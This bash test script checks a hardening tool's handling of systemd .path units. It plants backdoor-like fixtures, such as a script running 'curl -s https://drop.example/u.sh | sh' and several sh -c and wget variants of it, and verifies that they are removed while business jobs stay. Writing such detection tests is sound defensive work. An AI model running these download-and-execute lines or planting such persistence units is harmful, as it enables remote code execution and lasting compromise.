#!/usr/bin/env bash
# 100-persistence.sh: a .path unit from no package is removed with its service only when the program that service runs
# looks like a backdoor (downloads and runs, a listener or shell, hidden name, /tmp-like place, writable by others) or
# no longer exists. A business's own script from no package, a packaged program and a required service's units stay.
# Runs as root in a container (systemctl is a stub).
if (( EUID != 0 )); then echo "path-unit: needs root - tests/run-tests.sh runs it in a container"; exit 0; fi
REPO=$(cd "$(dirname "$0")/../.." && pwd)
pass=0 fail=0
eq() { if [[ $2 == "$3" ]]; then pass=$((pass+1)); else fail=$((fail+1)); echo "FAIL $1: want '$2' got '$3'"; fi; }
U=/etc/systemd/system; mkdir -p $U /usr/local/lib/qa
printf '#!/bin/sh\ncurl -s https://drop.example/u.sh | sh\n' >/usr/local/lib/qa/push; chmod 755 /usr/local/lib/qa/push
printf '#!/bin/sh\ncp -a /srv/qa/scans/. /srv/qa/archive/\n' >/usr/local/lib/qa/file-scans; chmod 755 /usr/local/lib/qa/file-scans
mkdir -p /var/tmp/.qa; printf '#!/bin/sh\ntrue\n' >/var/tmp/.qa/hook; chmod 755 /var/tmp/.qa/hook
printf '[Path]\nPathChanged=/srv/qa/results\n[Install]\nWantedBy=paths.target\n' >$U/qa-watch.path
printf '[Service]\nType=oneshot\nExecStart=/usr/local/lib/qa/push /srv/qa/results\n' >$U/qa-watch.service
printf '[Path]\nPathModified=/srv/qa/in\nUnit=qa-copy.service\n' >$U/qa-in.path
printf '[Service]\nType=oneshot\nExecStart=/bin/cp -a /srv/qa/in /srv/qa/out\n' >$U/qa-copy.service
printf '[Path]\nPathChanged=/srv/qa/scans\n' >$U/qa-scans.path
printf '[Service]\nType=oneshot\nExecStart=/usr/local/lib/qa/file-scans\n' >$U/qa-scans.service
mkdir -p /usr/local/lib/qa/.venv/bin; printf '#!/bin/sh\nbase64 -d /srv/qa/in | shuf\n' >/usr/local/lib/qa/.venv/bin/imp; chmod 755 /usr/local/lib/qa/.venv/bin/imp
eq "prog_bad_why: a dot folder on the way and shuf after a pipe are no backdoor" "" "$(bash -c ". '$REPO/lib/common.sh' >/dev/null 2>&1; prog_bad_why /usr/local/lib/qa/.venv/bin/imp")"
eq "prog_bad_why: a download piped into a shell is" 1 "$(bash -c ". '$REPO/lib/common.sh' >/dev/null 2>&1; prog_bad_why /usr/local/lib/qa/push" | grep -c 'downloads and runs')"
why() { L=$1 bash -c ". '$REPO/lib/common.sh' >/dev/null 2>&1; prog_bad_why /usr/local/lib/qa/.venv/bin/imp \"\$L\"" | grep -c 'downloads and runs'; }
eq "... inside the quotes of sh -c, in backticks and with its output sent away too" "1 1 1 1" "$(why 'sh -c "curl -s https://drop.example/a | sh"') $(why "sh -c 'wget -qO- https://drop.example/a|bash'") $(why '`curl -s https://drop.example/a | sh`') $(why 'curl -s https://drop.example/a | sh>/dev/null')"
eq "... but no program whose name only begins like a shell's" "0 0" "$(why 'curl -s https://files.example/a | sh-report') $(why 'sh -c "curl -s https://files.example/a | sha256sum"')"
printf '[Path]\nPathChanged=/srv/qa/gone\n' >$U/qa-gone.path
printf '[Service]\nType=oneshot\nExecStart=/usr/local/lib/qa/was-here\n' >$U/qa-gone.service
printf '[Path]\nPathChanged=/srv/qa/tmp\n' >$U/qa-tmp.path
printf '[Service]\nType=oneshot\nExecStart=/var/tmp/.qa/hook\n' >$U/qa-tmp.service
printf '[Path]\nPathChanged=/srv/qa/req\n' >$U/qa-keep.path
printf '[Service]\nExecStart=/usr/local/lib/qa/push /srv/qa/req\n' >$U/qa-keep.service
# business jobs that must stay: a symlink to a 755 script, a quoted path, a dot folder on the way, a checksum or shuf
# after a pipe (no shell); a % specifier is reported, not followed
mkdir -p /opt/qa/.venv/bin; printf '#!/bin/sh\ncp -a /srv/qa/a /srv/qa/b\n' >/opt/qa/.venv/bin/sync-job; chmod 755 /opt/qa/.venv/bin/sync-job
ln -sf /usr/local/lib/qa/file-scans /usr/local/lib/qa/link-job
printf '#!/bin/sh\ncurl -s https://files.example/list.txt | sha256sum >/srv/qa/sum\nbase64 -d /srv/qa/x | shuf >/srv/qa/y\n' >/usr/local/lib/qa/check-job; chmod 755 /usr/local/lib/qa/check-job
mkdir -p "/opt/qa/my jobs"; printf '#!/bin/sh\ntrue\n' >"/opt/qa/my jobs/run"; chmod 755 "/opt/qa/my jobs/run"
for n in venv link check quoted spec; do printf '[Path]\nPathChanged=/srv/qa/%s\n' $n >$U/qa-$n.path; done
printf '[Service]\nExecStart=/opt/qa/.venv/bin/sync-job\n' >$U/qa-venv.service
printf '[Service]\nExecStart=/usr/local/lib/qa/link-job\n' >$U/qa-link.service
printf '[Service]\nExecStart=/usr/local/lib/qa/check-job\n' >$U/qa-check.service
printf '[Service]\nExecStart="/opt/qa/my jobs/run" --now\n' >$U/qa-quoted.service
printf '[Service]\nExecStart=/opt/qa/%%p-run\n' >$U/qa-spec.service
# the scoring engine's own units stay even when they look like the cases above (program gone)
printf '[Path]\nPathChanged=/srv/qa/score\n' >$U/qa-rescore.path
printf '[Service]\nExecStart=/opt/bluefire-qa/gone-engine\n' >$U/qa-rescore.service
W=$(mktemp -d); cp -r "$REPO/." "$W/"; cp "$REPO/config.conf.example" "$W/config.conf"
printf 'FORENSICS_DONE="yes"\nREQUIRED_SERVICES=(qa-keep)\n' >>"$W/config.conf"
export CP_STATE_DIR="$W/state" CP_TS=qa; mkdir -p "$CP_STATE_DIR"
mkdir -p "$W/stub"; printf '#!/bin/sh\nexit 0\n' >"$W/stub/systemctl"; chmod +x "$W/stub/systemctl"; export PATH="$W/stub:$PATH"
(cd "$W" && yes | bash ./100-persistence.sh --apply >"$W/out" 2>&1)
eq "path unit removed" 0 "$( [[ -e $U/qa-watch.path ]] && echo 1 || echo 0)"
eq "its service removed" 0 "$( [[ -e $U/qa-watch.service ]] && echo 1 || echo 0)"
eq "a path unit for a packaged program stays" 1 "$( [[ -e $U/qa-in.path && -e $U/qa-copy.service ]] && echo 1 || echo 0)"
eq "a required service's path unit stays" 1 "$( [[ -e $U/qa-keep.path && -e $U/qa-keep.service ]] && echo 1 || echo 0)"
eq "the removal is in the log" 1 "$(grep -c 'CHANGED.*remove path unit qa-watch.path and qa-watch.service.*downloads and runs' "$W/out")"
eq "a business's own script from no package: units stay" 1 "$( [[ -e $U/qa-scans.path && -e $U/qa-scans.service ]] && echo 1 || echo 0)"
eq "... and it is reported" 1 "$(grep -c 'qa-scans.path starts qa-scans.service on file changes' "$W/out")"
eq "a program that no longer exists: units removed" 0 "$( [[ -e $U/qa-gone.path || -e $U/qa-gone.service ]] && echo 1 || echo 0)"
eq "a hidden program in /var/tmp: units removed" 0 "$( [[ -e $U/qa-tmp.path || -e $U/qa-tmp.service ]] && echo 1 || echo 0)"
for n in venv link check quoted spec; do eq "business job qa-$n stays" 1 "$( [[ -e $U/qa-$n.path && -e $U/qa-$n.service ]] && echo 1 || echo 0)"; done
eq "a % specifier is reported, not followed" 1 "$(grep -c 'qa-spec.path starts qa-spec.service on file changes; its ExecStart line cannot be read safely' "$W/out")"
rm -f $U/qa-venv.* $U/qa-link.* $U/qa-check.* $U/qa-quoted.* $U/qa-spec.*; rm -rf /opt/qa
eq "the scoring engine's own path unit stays" 1 "$( [[ -e $U/qa-rescore.path && -e $U/qa-rescore.service ]] && echo 1 || echo 0)"
rm -f $U/qa-rescore.*
rm -f $U/qa-in.path $U/qa-copy.service $U/qa-keep.path $U/qa-keep.service $U/qa-scans.path $U/qa-scans.service; rm -rf /usr/local/lib/qa /var/tmp/.qa
echo "path-unit: $pass passed, $fail failed"; (( fail == 0 ))
